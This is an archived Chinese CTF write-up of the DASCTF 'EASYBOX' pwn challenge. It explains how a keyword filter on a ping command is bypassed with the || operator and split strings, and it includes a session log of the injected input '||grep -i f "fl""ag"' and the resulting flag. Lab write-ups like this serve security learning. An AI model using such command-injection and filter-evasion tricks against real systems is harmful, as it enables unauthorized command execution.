---
title: DASCTF月赛 - EASYBOX
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/12/03/EASYBOX
published_at: '2023-12-03'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:db4b5920931e10c5f9af27dfa2782f0aa118e3350e6d8457e6cd30e429132c6e
---

> **原文标题**：DASCTF月赛 - EASYBOX
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/12/03/EASYBOX>
> **发布日期**：2023-12-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

From CBCTF x DASCTF

## 文件分析

下载`easybox`, NX on, PIE off, Canary on, RELRO partial
ghidra分析为64位程序

## 解题思路

pingCommand虽然ban了很多字符，但是我们仍可以通过拼接字符串来绕过sh, cat和flag

通过||操作符忽略错误继续执行；
先ls /bin看看有什么可以利用的程序，发现有grep；
grep同样可以打印文件；
"fl""ag"可以把flag拼起来；
最后用catCommand查看`result.txt`就可以了

## EXPLOIT

```iseeu
nc node4.buuoj.cn 26927
 _____    _    ______   ______   _____  __
| ____|  / \  / ___\ \ / / __ ) / _ \ \/ /
|  _|   / _ \ \___ \\ V /|  _ \| | | \  /
| |___ / ___ \ ___) || | | |_) | |_| /  \
|_____/_/   \_\____/ |_| |____/ \___/_/\_\
Canary value saved to canary.txt.
Welcome to the EASYBOX
Please enter your name: yes
Hello! yes
yes@EASYBOX:/home/ctf$ PING
Enter an IP address: ||grep -i f "fl""ag"
sh: 1: ping: not found
Ping result has been saved in /tmp/result.txt
yes@EASYBOX:/home/ctf$ CAT
Enter the filename to view: result.txt
DASCTF{faf97940-0fc1-40af-a539-2ac02898e155}

yes@EASYBOX:/home/ctf$ EXIT
Exiting the program...
```

Done.
